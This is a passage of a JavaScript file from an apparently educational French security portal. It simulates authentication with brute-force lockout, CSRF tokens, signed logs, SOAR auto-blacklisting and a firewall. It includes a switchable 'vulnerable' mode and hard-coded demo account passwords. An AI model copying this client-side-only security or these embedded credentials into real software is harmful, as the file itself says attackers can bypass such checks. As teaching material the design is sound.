/* =====================================================================
 * CyberPortal — js/app.js
 * Orchestration : base locale (localStorage), IAM / RBAC / sessions, tickets signés,
 * coffre-fort AES-GCM, SIEM chaîné + SOAR, graphiques Canvas, pare-feu simulé,
 * RGPD / NIS2, mode Sécurisé / Vulnérable, Factory Reset.
 *
 * ⚠ Pédagogique : toute la logique de sécurité s'exécute dans le navigateur.
 *   Un attaquant maître de son navigateur peut la contourner : en production,
 *   chaque contrôle doit être rejoué côté serveur (voir README, « client-side vs server-side »).
 * ===================================================================== */
(function () {
  'use strict';
  const S = window.CPSec, N = window.CPNet;
  const $ = (s, r) => (r || document).querySelector(s);
  const $$ = (s, r) => Array.from((r || document).querySelectorAll(s));
  const esc = S.escapeHTML;
  const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

  /* ------------------------------------------------------------------ */
  /* Constantes & état                                                  */
  /* ------------------------------------------------------------------ */
  const IDLE_MS = 10 * 60 * 1000;        // verrouillage d'écran
  const LOCK_MS = 15 * 60 * 1000;        // verrouillage de compte
  const MAX_FAILS = 5;                   // échecs avant verrouillage
  const MIN_HUMAN_MS = 800;              // délai humain minimum
  const MAX_FILE = 1.5 * 1024 * 1024;    // taille max d'un fichier (quota localStorage)
  const LOG_MAX = 1500;
  const SEV_ORDER = { INFO: 0, LOW: 1, MEDIUM: 2, HIGH: 3, CRITICAL: 4 };
  const SEV_WEIGHT = { INFO: 0, LOW: 1, MEDIUM: 3, HIGH: 7, CRITICAL: 12 };

  const DEMO = {
    admin: { id: 'u_admin', email: 'admin@cyberportal.fr', password: 'Admin@CIEL2026!', name: 'Administrateur SOC', role: 'ADMIN' },
    client: { id: 'u_client', email: 'client@cyberportal.fr', password: 'Client@CIEL2026!', name: 'Camille Client', role: 'USER' }
  };
  const DUMMY_PWD = { algo: 'PBKDF2-SHA256', iter: 100000, salt: '00'.repeat(16), hash: '00'.repeat(32) };

  const state = {
    session: null, vaultKey: null, keys: null, settings: null, ip: null, pending: null, locked: false,
    last: Date.now(), lockWatch: null, flash: null, lastAudit: null, route: 'login',
    tamperSeen: new Set(), xssSeen: new Set(), mySecret: null, unlockFails: 0, soundOn: true, bruteRunning: false
  };

  /* ------------------------------------------------------------------ */
  /* Stockage (localStorage, avec repli mémoire si indisponible)        */
  /* ------------------------------------------------------------------ */
  const Store = (() => {
    const mem = new Map(); let ls = null;
    try { ls = window.localStorage; ls.setItem('__cp_t', '1'); ls.removeItem('__cp_t'); } catch (e) { ls = null; }
    return {
      persistent: !!ls,
      raw(k) { return ls ? ls.getItem(k) : (mem.has(k) ? mem.get(k) : null); },
      setRaw(k, v) { if (ls) ls.setItem(k, v); else mem.set(k, v); },
      get(k, d) { try { const r = this.raw(k); return r === null || r === undefined ? (d === undefined ? null : d) : JSON.parse(r); } catch (e) { return d === undefined ? null : d; } },
      set(k, v) { this.setRaw(k, JSON.stringify(v)); },
      del(k) { if (ls) ls.removeItem(k); else mem.delete(k); },
      keys() {
        if (ls) { const a = []; for (let i = 0; i < ls.length; i++) { const k = ls.key(i); if (k && k.indexOf('cp_') === 0) a.push(k); } return a; }
        return Array.from(mem.keys()).filter((k) => k.indexOf('cp_') === 0);
      },
      purge() { this.keys().forEach((k) => this.del(k)); }
    };
  })();
  const sess = {
    get(k) { try { return window.sessionStorage.getItem(k); } catch (e) { return null; } },
    set(k, v) { try { window.sessionStorage.setItem(k, v); } catch (e) { /* ignore */ } }
  };

  /* ------------------------------------------------------------------ */
  /* Utilitaires UI                                                     */
  /* ------------------------------------------------------------------ */
  const fmtClock = (iso) => new Date(iso).toLocaleTimeString('fr-FR');
  const fmtDT = (iso) => new Date(iso).toLocaleString('fr-FR');
  const mmss = (ms) => { const s = Math.max(0, Math.ceil(ms / 1000)); return String(Math.floor(s / 60)).padStart(2, '0') + ':' + String(s % 60).padStart(2, '0'); };
  const fmtSize = (n) => (n < 1024 ? n + ' o' : (n < 1048576 ? (n / 1024).toFixed(1) + ' Ko' : (n / 1048576).toFixed(2) + ' Mo'));
  const sevBadge = (s) => '<span class="sev sev-' + esc(s) + '">' + esc(s) + '</span>';
  function download(name, mime, content) {
    const url = URL.createObjectURL(new Blob([content], { type: mime }));
    const a = document.createElement('a'); a.href = url; a.download = name; document.body.appendChild(a); a.click(); a.remove();
    setTimeout(() => URL.revokeObjectURL(url), 1500);
  }
  function setMsg(el, text, type) { el.textContent = text || ''; el.className = 'form-msg' + (type ? ' ' + type : ''); }
  function toast(msg, type, ms) {
    const t = document.createElement('div'); t.className = 'toast ' + (type || 'info'); t.textContent = msg;
    $('#toasts').appendChild(t); setTimeout(() => t.remove(), ms || 5500);
  }
  const Modal = {
    open(o) {
      const bd = document.createElement('div'); bd.className = 'modal-backdrop';
      const m = document.createElement('div'); m.className = 'modal' + (o.wide ? ' wide' : '') + (o.danger ? ' danger' : '') + (o.extra ? ' ' + o.extra : '');
      m.setAttribute('role', 'dialog'); m.setAttribute('aria-modal', 'true');
      m.innerHTML = '<h3>' + esc(o.title) + '</h3><div class="modal-body">' + (o.html || '') + '</div><div class="modal-actions"></div>';
      let closed = false;
      const onKey = (e) => { if (e.key === 'Escape') api.close(); };
      const api = { el: m, close() { if (closed) return; closed = true; bd.remove(); document.removeEventListener('keydown', onKey); if (o.onClose) o.onClose(); } };
      (o.actions || []).forEach((a) => {
        const b = document.createElement('button'); b.type = 'button'; b.className = 'btn ' + (a.cls || ''); b.textContent = a.label;
        b.addEventListener('click', async () => { if (a.onClick) { const r = await a.onClick(api); if (r === false) return; } api.close(); });
        $('.modal-actions', m).appendChild(b);
      });
      document.addEventListener('keydown', onKey);
      bd.appendChild(m); $('#modalRoot').appendChild(bd);
      const f = m.querySelector('input,textarea,button'); if (f) f.focus();
      return api;
    },
    confirm(o) {
      return new Promise((res) => {
        let decided = false;
        const html = '<p>' + o.message + '</p>' + (o.requireText ? '<label for="mconfirm">Tapez <b>' + esc(o.requireText) + '</b> pour confirmer</label><input type="text" id="mconfirm" autocomplete="off">' : '');
        const m = Modal.open({
          title: o.title, html, danger: o.danger,
          onClose: () => { if (!decided) { decided = true; res(false); } },
          actions: [
            { label: 'Annuler', onClick: () => { decided = true; res(false); } },
            { label: o.confirmText || 'Confirmer', cls: o.danger ? 'btn-danger' : 'btn-primary', onClick: () => {
              if (o.requireText && $('#mconfirm', m.el).value.trim() !== o.requireText) { $('#mconfirm', m.el).focus(); return false; }
              decided = true; res(true);
            } }
          ]
        });
      });
    }
  };

  /* ------------------------------------------------------------------ */
  /* Paramètres (modes de défense, SOAR, pare-feu, liste noire)         */
  /* ------------------------------------------------------------------ */
  function defaultSettings() {
    return {
      mode: { xss: true, bruteforce: true, magicbytes: true, twofa: true },
      soar: { enabled: true, threshold: 5, quarantine: true },
      firewall: {
        policy: 'DENY', rules: [
          { id: 1, enabled: true, action: 'DENY', src: '198.51.100.0/24', proto: 'ANY', port: '*', desc: 'Plage attaquante connue (CTI)' },
          { id: 2, enabled: true, action: 'ALLOW', src: 'any', proto: 'TCP', port: '443', desc: 'HTTPS public du portail' },
          { id: 3, enabled: true, action: 'DENY', src: 'any', proto: 'TCP', port: '23', desc: 'Telnet interdit' }
        ]
      },
      blacklist: [], ipFails: {}, revoked: [], soarFrom: {}
    };
  }
  function mergeSettings(s) {
    const d = defaultSettings();
    if (!s || typeof s !== 'object') return d;
    return {
      mode: Object.assign(d.mode, s.mode), soar: Object.assign(d.soar, s.soar),
      firewall: (s.firewall && Array.isArray(s.firewall.rules)) ? { policy: s.firewall.policy === 'ALLOW' ? 'ALLOW' : 'DENY', rules: s.firewall.rules } : d.firewall,
      blacklist: Array.isArray(s.blacklist) ? s.blacklist : [], ipFails: s.ipFails || {}, revoked: Array.isArray(s.revoked) ? s.revoked : [], soarFrom: s.soarFrom || {}
    };
  }
  function settings() { if (!state.settings) state.settings = mergeSettings(Store.get('cp_settings')); return state.settings; }
  function saveSettings() { Store.set('cp_settings', state.settings); }

  /* ------------------------------------------------------------------ */
  /* IP source simulée                                                  */
  /* ------------------------------------------------------------------ */
  function genIp() { return '203.0.113.' + (S.U.randInt(253) + 2); }   // TEST-NET-3 (RFC 5737)
  function initIp() { state.ip = sess.get('cp_ip') || genIp(); sess.set('cp_ip', state.ip); $('#chipIp').textContent = 'IP ' + state.ip; }
  function newIp() { state.ip = genIp(); sess.set('cp_ip', state.ip); $('#chipIp').textContent = 'IP ' + state.ip; toast('Nouvelle IP source simulée : ' + state.ip, 'info'); }

  /* ------------------------------------------------------------------ */
  /* Catalogue d'événements SIEM (MITRE ATT&CK)                         */
  /* ------------------------------------------------------------------ */
  const EVENTS = {
    SYSTEM_INIT: { t: '—', n: 'Initialisation du portail', sev: 'INFO' },
    LOGIN_SUCCESS: { t: 'T1078', n: 'Valid Accounts', sev: 'INFO', ok: 1 },
    LOGIN_FAIL: { t: 'T1110', n: 'Brute Force', sev: 'LOW', g: 'Brute Force', b: 1 },
    LOGIN_BLOCKED_LOCK: { t: 'T1110', n: 'Brute Force', sev: 'MEDIUM', g: 'Brute Force', b: 1 },
    LOGIN_BLOCKED_IP: { t: 'T1110', n: 'Brute Force', sev: 'HIGH', g: 'Brute Force', b: 1 },
    ACCOUNT_LOCK: { t: 'T1110', n: 'Brute Force', sev: 'HIGH', g: 'Brute Force' },
    IP_BAN: { t: 'T1110', n: 'Brute Force', sev: 'CRITICAL', g: 'Brute Force' },
    CAPTCHA_FAIL: { t: 'T1110', n: 'Brute Force', sev: 'LOW', g: 'Automatisation', b: 1 },
    BOT_DETECTED: { t: 'T1595', n: 'Active Scanning', sev: 'MEDIUM', g: 'Automatisation', b: 1 },
    MFA_FAIL: { t: 'T1110', n: 'Brute Force (MFA)', sev: 'MEDIUM', g: 'Brute Force', b: 1 },
    MFA_BYPASS: { t: 'T1556', n: 'Modify Authentication Process', sev: 'MEDIUM', g: 'Accès / privilèges' },
    XSS_ATTEMPT: { t: 'T1059.007', n: 'JavaScript (XSS)', sev: 'HIGH', g: 'XSS / Injection' },
    XSS_EXECUTED: { t: 'T1059.007', n: 'JavaScript (XSS)', sev: 'CRITICAL', g: 'XSS / Injection' },
    CSP_VIOLATION: { t: 'T1059.007', n: 'JavaScript (XSS)', sev: 'HIGH', g: 'XSS / Injection' },
    CSRF_REJECT: { t: 'T1185', n: 'Browser Session Hijacking', sev: 'HIGH', g: 'XSS / Injection' },
    FILE_BLOCKED_MAGIC: { t: 'T1204.002', n: 'Malicious File', sev: 'HIGH', g: 'Fichiers malveillants' },
    FILE_HIGH_ENTROPY: { t: 'T1486', n: 'Data Encrypted for Impact', sev: 'HIGH', g: 'Fichiers malveillants' },
    FILE_UNSAFE_ACCEPTED: { t: 'T1204.002', n: 'Malicious File', sev: 'MEDIUM', g: 'Fichiers malveillants' },
    FILE_UPLOAD: { t: 'T1105', n: 'Ingress Tool Transfer', sev: 'INFO' },
    FILE_DOWNLOAD: { t: '—', n: 'Téléchargement', sev: 'INFO' },
    FILE_DELETE: { t: '—', n: 'Suppression', sev: 'INFO' },
    FILE_INTEGRITY_FAIL: { t: 'T1565.001', n: 'Stored Data Manipulation', sev: 'HIGH', g: 'Intégrité' },
    TICKET_CREATE: { t: '—', n: 'Ticket créé', sev: 'INFO' },
    TICKET_UPDATE: { t: '—', n: 'Ticket modifié', sev: 'INFO' },
    TICKET_TAMPER: { t: 'T1565.001', n: 'Stored Data Manipulation', sev: 'HIGH', g: 'Intégrité' },
    LOG_TAMPER: { t: 'T1070', n: 'Indicator Removal', sev: 'CRITICAL', g: 'Intégrité' },
    USER_TAMPER: { t: 'T1098', n: 'Account Manipulation', sev: 'CRITICAL', g: 'Accès / privilèges' },
    ACCESS_DENIED: { t: 'T1548', n: 'Abuse Elevation Control Mechanism', sev: 'HIGH', g: 'Accès / privilèges' },
    TOKEN_INVALID: { t: 'T1550', n: 'Use Alternate Authentication Material', sev: 'HIGH', g: 'Accès / privilèges' },
    SESSION_LOCK: { t: '—', n: 'Session verrouillée', sev: 'INFO' },
    SESSION_END: { t: '—', n: 'Fin de session', sev: 'INFO' },
    HTTPS_DOWNGRADE: { t: 'T1557', n: 'Adversary-in-the-Middle', sev: 'CRITICAL', g: 'Réseau' },
    FIREWALL_DENY: { t: 'T1190', n: 'Exploit Public-Facing Application', sev: 'MEDIUM', g: 'Réseau', b: 1 },
    FIREWALL_CHANGE: { t: '—', n: 'Règle pare-feu modifiée', sev: 'INFO' },
    MODE_CHANGE: { t: 'T1562.001', n: 'Impair Defenses', sev: 'HIGH' },
    SOAR_ACTION: { t: 'SOAR', n: 'Réponse automatisée', sev: 'CRITICAL' },
    SOAR_QUARANTINE: { t: 'SOAR', n: 'Quarantaine automatique', sev: 'CRITICAL' },
    REGISTER: { t: 'T1136', n: 'Create Account', sev: 'INFO' },
    GDPR_ERASURE: { t: '—', n: 'Effacement RGPD', sev: 'INFO' },
    GDPR_EXPORT: { t: '—', n: 'Export RGPD', sev: 'INFO' },
    ADMIN_ACTION: { t: '—', n: 'Action administrateur', sev: 'INFO' },
    FACTORY_RESET: { t: '—', n: 'Réinitialisation d\'usine', sev: 'MEDIUM' }
  };
  const SOAR_EXCLUDE = new Set(['SOAR_ACTION', 'SOAR_QUARANTINE', 'IP_BAN']);

  /* ------------------------------------------------------------------ */
  /* SIEM : journalisation chaînée SHA-256                              */
  /* ------------------------------------------------------------------ */
  const getLogs = () => { const l = Store.get('cp_logs', []); return Array.isArray(l) ? l : []; };
  let logQueue = Promise.resolve();
  let lastAlert = 0;

  /** Ajoute un événement au journal (sérialisé par une file pour garantir le chaînage). */
  function logEvent(event, opts) {
    opts = opts || {};
    const def = EVENTS[event] || { t: '—', n: event, sev: 'INFO' };
    const e = {                                  // champs capturés immédiatement (ordre chronologique garanti)
      id: 0, ts: new Date().toISOString(), ip: opts.ip || state.ip || '0.0.0.0', ua: (navigator.userAgent || '').slice(0, 120),
      event, technique: def.t, severity: opts.sev || def.sev,
      user: opts.user || (state.session ? state.session.user.email : 'anonymous'),
      msg: String(opts.msg || def.n).slice(0, 300), prev: ''
    };
    const job = logQueue.then(async () => {
      let logs = getLogs();
      const meta = Store.get('cp_logs_meta', null) || { basePrev: S.GENESIS, baseId: 1, total: 0 };
      e.prev = logs.length ? logs[logs.length - 1].hash : meta.basePrev;
      e.id = logs.length ? logs[logs.length - 1].id + 1 : meta.baseId;
      e.hash = await S.logHash(e);
      logs.push(e);
      if (logs.length > LOG_MAX) {                 // rotation : on conserve le chaînage via basePrev/baseId
        const removed = logs.splice(0, 300);
        meta.basePrev = removed[removed.length - 1].hash; meta.baseId = logs[0].id;
      }
      meta.total = (meta.total || 0) + 1; meta.head = e.hash;
      meta.sig = await S.hmacHex(state.keys, meta.head + '|' + meta.total);
      try { Store.set('cp_logs', logs); Store.set('cp_logs_meta', meta); }
      catch (err) { console.error('Quota localStorage dépassé (logs)', err); }
      return e;
    }).catch((err) => { console.error('Erreur journalisation', err); return null; });
    logQueue = job.then(() => undefined);
    job.then((ev) => { if (ev) onLogAppended(ev); });
    return job;
  }

  function onLogAppended(e) {
    if (e.severity === 'CRITICAL') alertCritical();
    if (state.route === 'soc') { clearTimeout(onLogAppended.t); onLogAppended.t = setTimeout(renderSocData, 250); }
    soarEvaluate(e);
  }

  function alertCritical() {
    const now = Date.now(); if (now - lastAlert < 1500) return; lastAlert = now;
    const f = $('#flash'); f.classList.remove('on'); void f.offsetWidth; f.classList.add('on');
    if (!state.soundOn) return;
    try {
      const AC = window.AudioContext || window.webkitAudioContext; if (!AC) return;
      const ctx = new AC(); const t0 = ctx.currentTime;
      [880, 660, 880].forEach((fr, i) => {
        const o = ctx.createOscillator(), g = ctx.createGain(); o.type = 'square'; o.frequency.value = fr;
        g.gain.setValueAtTime(0.0001, t0 + i * 0.22); g.gain.exponentialRampToValueAtTime(0.12, t0 + i * 0.22 + 0.02); g.gain.exponentialRampToValueAtTime(0.0001, t0 + i * 0.22 + 0.2);
        o.connect(g); g.connect(ctx.destination); o.start(t0 + i * 0.22); o.stop(t0 + i * 0.22 + 0.21);
      });
      setTimeout(() => ctx.close && ctx.close(), 1200);
    } catch (e) { /* audio bloqué : non critique */ }
  }

  /* --- SOAR --- */
  function addBlacklist(ip, reason) {
    const st = settings(); if (st.blacklist.some((b) => b.ip === ip)) return false;
    st.blacklist.push({ ip, ts: new Date().toISOString(), reason }); saveSettings(); return true;
  }
  async function soarEvaluate(e) {
    const st = settings();
    if (!st.soar.enabled || SOAR_EXCLUDE.has(e.event) || SEV_ORDER[e.severity] < SEV_ORDER.HIGH) return;
    if (st.blacklist.some((b) => b.ip === e.ip)) return;
    const from = st.soarFrom[e.ip] || 0, now = Date.now();
    const n = getLogs().filter((l) => l.ip === e.ip && SEV_ORDER[l.severity] >= SEV_ORDER.HIGH && !SOAR_EXCLUDE.has(l.event) && now - Date.parse(l.ts) < 5 * 60000 && Date.parse(l.ts) > from).length;
    if (n < st.soar.threshold) return;
    addBlacklist(e.ip, 'SOAR : ' + n + ' événements HIGH/CRITICAL en 5 min');
    let extra = '';
    if (state.session && state.session.payload.ip === e.ip) { extra = ' + session de ' + state.session.user.email + ' révoquée'; }
    await logEvent('SOAR_ACTION', { ip: e.ip, user: 'SOAR', msg: 'Seuil dépassé (' + n + '/' + st.soar.threshold + ') : IP ' + e.ip + ' placée en liste noire' + extra });
    toast('🤖 SOAR : IP ' + e.ip + ' bloquée automatiquement (' + n + ' événements graves).', 'bad', 8000);
    if (state.session && state.session.payload.ip === e.ip) {
      st.revoked.push(state.session.payload.jti); saveSettings();
      await endSession('🤖 Session bloquée par le SOAR : activité malveillante détectée depuis votre IP.', 'SESSION_END', 'Session révoquée par SOAR');
    }
    if (state.route === 'admin') renderAdmin();
  }

  /* ------------------------------------------------------------------ */
  /* Initialisation de la base (comptes par défaut garantis)            */
  /* ------------------------------------------------------------------ */
  const getUsers = () => { const u = Store.get('cp_users', []); return Array.isArray(u) ? u : []; };
  const saveUsers = (u) => Store.set('cp_users', u);
  async function userSig(u) { return S.hmacHex(state.keys, [u.id, u.email, u.role].join('|')); }
  const userValid = (u) => !!(u && u.pwd && u.pwd.hash && u.pwd.salt && u.totpSecret && u.vaultSalt && u.role && u.email);

  async function buildUser(def, pw, old) {
    const u = {
      id: def.id || ('u_' + S.U.toHex(S.U.random(5))), email: def.email, name: def.name, role: def.role,
      pwd: await S.hashPassword(pw),
      totpSecret: (old && old.totpSecret) || S.newTotpSecret(),
      vaultSalt: (old && old.vaultSalt) || S.U.toHex(S.U.random(16)),
      created: (old && old.created) || new Date().toISOString(),
      consent: (old && old.consent) || { rgpd: true, ts: new Date().toISOString(), version: '1.0' },
      failed: 0, lockUntil: 0, status: 'active'
    };
    u.rsig = await userSig(u);
    return u;
  }
  /** Crée (ou répare) les deux comptes de démonstration. */
  async function ensureDefaultUsers(repair) {
    const users = getUsers(); let changed = false;
    for (const def of Object.values(DEMO)) {
      const i = users.findIndex((x) => x && x.email === def.email);
      const old = i >= 0 ? users[i] : null;
      if (repair || !userValid(old)) {
        const u = await buildUser(def, def.password, userValid(old) ? old : null);
        if (i >= 0) users[i] = u; else users.push(u);
        changed = true;
      }
    }
    if (changed) saveUsers(users.filter(Boolean));
  }

  const ticketCanon = (t) => JSON.stringify([t.id, t.title, t.desc, t.severity, t.category, t.owner, t.created]);
  async function seedDemoData() {
    if (Array.isArray(Store.get('cp_tickets'))) return;
    const base = Date.now() - 3600 * 1000 * 5; const list = [];
    const seeds = [
      ['Mail de phishing reçu (fausse facture)', 'Phishing', 'Haute', 'Un e-mail prétendant venir du service comptabilité demande de cliquer sur un lien pour « régler une facture urgente ». Domaine expéditeur : compta-cyberportaI.com (majuscule I à la place du l).', 'En cours'],
      ['Poste lent après installation d\'un logiciel', 'Malware / Ransomware', 'Moyenne', 'Le poste du client est devenu très lent après l\'installation d\'un utilitaire téléchargé sur un site tiers. Suspicion de cryptominer.', 'Ouvert']
    ];
    for (let i = 0; i < seeds.length; i++) {
      const s = seeds[i];
      const t = { id: 'TCK-' + String(i + 1).padStart(4, '0'), title: S.neutralize(s[0], 100), desc: S.neutralize(s[3], 1000), severity: s[2], category: s[1], owner: DEMO.client.email, ownerId: DEMO.client.id, status: s[4], created: new Date(base + i * 1800000).toISOString() };
      t.sig = await S.sign(state.keys, ticketCanon(t)); list.push(t);
    }
    Store.set('cp_tickets', list);
  }
  async function initDB(afterReset) {
    let keys = Store.get('cp_keys');
    if (!keys || !keys.hmac) {
      if (getUsers().length) { Store.purge(); state.settings = null; }   // clés perdues : les signatures n'ont plus de sens
      keys = await S.generateSigningKeys(); Store.set('cp_keys', keys);
    }
    state.keys = keys;
    state.settings = null; Store.set('cp_settings', settings());
    if (!Array.isArray(Store.get('cp_vault'))) Store.set('cp_vault', []);
    await ensureDefaultUsers(false);
    await seedDemoData();
    if (!Store.get('cp_logs_meta')) {
      await logEvent('SYSTEM_INIT', { user: 'system', msg: 'Base initialisée — moteur ' + S.envInfo().engine + ' — stockage ' + (Store.persistent ? 'localStorage' : 'mémoire (localStorage indisponible)') });
    }
    Store.set('cp_version', '1.0');
    return afterReset;
  }

  /* ------------------------------------------------------------------ */
  /* Pare-feu simulé (ACL)                                              */
  /* ------------------------------------------------------------------ */
  function portMatch(spec, port) {
    spec = String(spec).trim(); if (spec === '*') return true;
    if (/^\d+$/.test(spec)) return Number(spec) === port;
    const m = /^(\d+)-(\d+)$/.exec(spec); return !!m && port >= +m[1] && port <= +m[2];
  }
  const validPort = (spec) => { spec = String(spec).trim(); if (spec === '*') return true; const m = /^(\d{1,5})(?:-(\d{1,5}))?$/.exec(spec); return !!m && +m[1] <= 65535 && (!m[2] || (+m[2] <= 65535 && +m[2] >= +m[1])); };
  function evalFirewall(ip, port, proto, fw) {
    fw = fw || settings().firewall;
    for (const r of fw.rules) {
      if (!r.enabled) continue;
      if (N.matchCidr(r.src, ip) && portMatch(r.port, port) && (r.proto === 'ANY' || r.proto === proto)) return { action: r.action, rule: r };
    }
    return { action: fw.policy, rule: null };
  }

  /* ------------------------------------------------------------------ */
  /* Authentification                                                   */
  /* ------------------------------------------------------------------ */
  const captchas = { login: null, register: null };
  function newCaptcha() {
    const op = ['+', '−', '×'][S.U.randInt(3)];
    let a = S.U.randInt(9) + 2, b = S.U.randInt(9) + 2;
    if (op === '−' && b > a) { const t = a; a = b; b = t; }
    const ans = op === '+' ? a + b : (op === '−' ? a - b : a * b);
    return { q: a + ' ' + op + ' ' + b + ' = ?', ans: String(ans), t: Date.now() };
  }
  function refreshCaptcha(name) { captchas[name] = newCaptcha(); $('#' + name + 'CaptchaQ').textContent = captchas[name].q; $('#' + name + 'CaptchaA').value = ''; }

  function rotateCsrf(form) { const i = form.querySelector('input[name=_csrf]'); if (i) i.value = S.csrfIssue(form.id); }
  function checkCsrf(form) {
    const i = form.querySelector('input[name=_csrf]');
    const ok = !!i && S.csrfVerify(form.id, i.value);
    rotateCsrf(form);
    if (!ok) { logEvent('CSRF_REJECT', { msg: 'Jeton anti-CSRF absent ou invalide sur le formulaire « ' + form.id + ' »' }); toast('Requête rejetée : jeton anti-CSRF invalide.', 'bad'); }
    return ok;
  }

  /** Pipeline d'authentification (pare-feu → liste noire → verrouillage → vérification PBKDF2 → compteurs). */
  async function attemptLogin(emailRaw, password) {
    const st = settings(), ip = state.ip, prot = st.mode.bruteforce;
    const email = String(emailRaw || '').trim().toLowerCase();
    const fw = evalFirewall(ip, 443, 'TCP');
    if (fw.action === 'DENY') {
      await logEvent('FIREWALL_DENY', { user: email, msg: 'Connexion refusée par le pare-feu (' + (fw.rule ? 'règle #' + fw.rule.id : 'politique par défaut') + ')' });
      return { status: 'firewall' };
    }
    if (prot) {
      const b = st.blacklist.find((x) => x.ip === ip);
      if (b) { await logEvent('LOGIN_BLOCKED_IP', { user: email, msg: 'Tentative depuis une IP en liste noire (' + b.reason + ')' }); return { status: 'banned' }; }
    }
    const users = getUsers(); const u = users.find((x) => x && x.email === email);
    if (u && prot && u.lockUntil && u.lockUntil > Date.now()) {
      await logEvent('LOGIN_BLOCKED_LOCK', { user: email, msg: 'Tentative sur compte verrouillé (reste ' + mmss(u.lockUntil - Date.now()) + ')' });
      return { status: 'locked', until: u.lockUntil };
    }
    let ok = false;
    if (u && u.status !== 'disabled') ok = await S.verifyPassword(password, u.pwd);
    else await S.verifyPassword(password, DUMMY_PWD);     // égalise le temps de réponse (anti-énumération)
    if (ok) {
      if (u.rsig !== await userSig(u)) {
        await logEvent('USER_TAMPER', { user: email, msg: 'Signature HMAC du compte invalide : rôle/identité modifiés dans le stockage' });
        return { status: 'integrity' };
      }
      u.failed = 0; u.lockUntil = 0; st.ipFails[ip] = 0; saveUsers(users); saveSettings();
      return { status: 'ok', user: u };
    }
    // --- échec ---
    if (u) u.failed = (u.failed || 0) + 1;
    st.ipFails[ip] = (st.ipFails[ip] || 0) + 1;
    const count = u ? u.failed : st.ipFails[ip];
    await logEvent('LOGIN_FAIL', { user: email || 'inconnu', msg: 'Échec d\'authentification (' + count + '/' + MAX_FAILS + ')' + (u ? (u.status === 'disabled' ? ' — compte désactivé' : '') : ' — compte inconnu') });
    let status = 'fail', until = 0;
    if (prot && ((u && u.failed >= MAX_FAILS) || st.ipFails[ip] >= MAX_FAILS)) {
      if (u) { u.lockUntil = Date.now() + LOCK_MS; u.failed = 0; until = u.lockUntil; await logEvent('ACCOUNT_LOCK', { user: email, msg: 'Compte verrouillé 15 min après ' + MAX_FAILS + ' échecs' }); }
      if (addBlacklist(ip, 'Brute-force sur ' + (email || 'compte inconnu'))) await logEvent('IP_BAN', { user: email, msg: 'IP ' + ip + ' ajoutée à la liste noire SOC (brute-force)' });
      st.ipFails[ip] = 0; status = 'locked';
    }
    saveUsers(users); saveSettings();
    return { status, until, remaining: Math.max(0, MAX_FAILS - count) };
  }

  async function startSession(user, vk) {
    const now = Date.now();
    const payload = { sub: user.id, email: user.email, name: user.name, role: user.role, ip: state.ip, iat: now, exp: now + 8 * 3600 * 1000, jti: S.U.toHex(S.U.random(8)) };
    const token = await S.makeToken(state.keys, payload);
    state.session = { token, payload, user: { id: user.id, email: user.email, name: user.name, role: user.role } };
    state.vaultKey = vk; state.locked = false; state.last = Date.now(); state.unlockFails = 0;
    await logEvent('LOGIN_SUCCESS', { user: user.email, msg: 'Authentification réussie (rôle ' + user.role + ', session ' + payload.jti + ')' });
  }
  async function validateSession() {
    if (!state.session) return false;
    const p = await S.readToken(state.keys, state.session.token);
    if (!p || p.jti !== state.session.payload.jti || settings().revoked.includes(p.jti)) {
      await logEvent('TOKEN_INVALID', { msg: 'Jeton de session invalide, expiré ou révoqué' });
      await endSession('Votre session n\'est plus valide. Reconnectez-vous.', 'SESSION_END', 'Session invalidée');
      return false;
    }
    state.session.payload = p; return true;
  }
  async function endSession(message, event, logMsg) {
    if (state.session) await logEvent(event || 'SESSION_END', { msg: logMsg || 'Déconnexion' });
    state.session = null; state.vaultKey = null; state.pending = null; state.locked = false; state.mySecret = null;
    $('#lockScreen').classList.add('hidden');
    $$('.modal-backdrop').forEach((m) => m.remove());
    state.flash = message || null;
    updateShell(); go('login');
  }
  function lockSession() {
    if (!state.session || state.locked) return;
    state.locked = true; $('#unlockPwd').value = ''; setMsg($('#unlockMsg'), '');
    $('#lockScreen').classList.remove('hidden'); $('#unlockPwd').focus();
    logEvent('SESSION_LOCK', { msg: 'Écran verrouillé après 10 min d\'inactivité' });
  }
  async function onUnlock(e) {
    e.preventDefault();
    const u = getUsers().find((x) => state.session && x.id === state.session.user.id);
    const ok = u && await S.verifyPassword($('#unlockPwd').value, u.pwd);
    if (ok) { state.locked = false; state.last = Date.now(); state.unlockFails = 0; $('#lockScreen').classList.add('hidden'); toast('Session déverrouillée.', 'ok'); }
    else {
      state.unlockFails++;
      await logEvent('LOGIN_FAIL', { msg: 'Échec de déverrouillage de session (' + state.unlockFails + '/3)' });
      setMsg($('#unlockMsg'), 'Mot de passe incorrect (' + state.unlockFails + '/3).', 'bad');
      if (state.unlockFails >= 3) await endSession('Trop d\'échecs de déverrouillage : session fermée.', 'SESSION_END', 'Session fermée (déverrouillage échoué)');
    }
  }

  const role = () => (state.session ? state.session.payload.role : null);
  function requireRole(r) {
    if (state.session && state.session.payload.role === r) return true;
    logEvent('ACCESS_DENIED', { msg: 'Action réservée au rôle ' + r + ' refusée' }); toast('Accès refusé : droits insuffisants.', 'bad'); return false;
  }

  /* --- Formulaire de connexion --- */
  function showMfa(on) { $('#loginForm').classList.toggle('hidden', on); $('#mfaForm').classList.toggle('hidden', !on); if (on) { $('#mfaCode').value = ''; setMsg($('#mfaMsg'), ''); $('#mfaCode').focus(); } }
  function updateLockBox() {
    const lw = state.lockWatch, box = $('#lockBox');
    if (lw && lw.until > Date.now()) { box.classList.remove('hidden'); $('#lockCountdown').textContent = mmss(lw.until - Date.now()); }
    else { box.classList.add('hidden'); if (lw) state.lockWatch = null; }
  }
  async function onLoginSubmit(e) {
    e.preventDefault();
    const f = e.target, msg = $('#loginMsg'); setMsg(msg, '');
    if (!checkCsrf(f)) return setMsg(msg, 'Formulaire rejeté (CSRF).', 'bad');
    const email = $('#loginEmail').value.trim(), pw = $('#loginPassword').value;
    if (!email || !pw) return setMsg(msg, 'Renseignez l\'e-mail et le mot de passe.', 'warn');
    const st = settings();
    if (st.mode.bruteforce) {
      const cap = captchas.login;
      if (Date.now() - cap.t < MIN_HUMAN_MS) {
        await logEvent('BOT_DETECTED', { user: email, msg: 'Soumission en ' + (Date.now() - cap.t) + ' ms (< ' + MIN_HUMAN_MS + ' ms) : comportement automatisé' });
        refreshCaptcha('login'); return setMsg(msg, 'Comportement automatisé détecté : soumission trop rapide. Réessayez.', 'bad');
      }
      if ($('#loginCaptchaA').value.trim() !== cap.ans) {
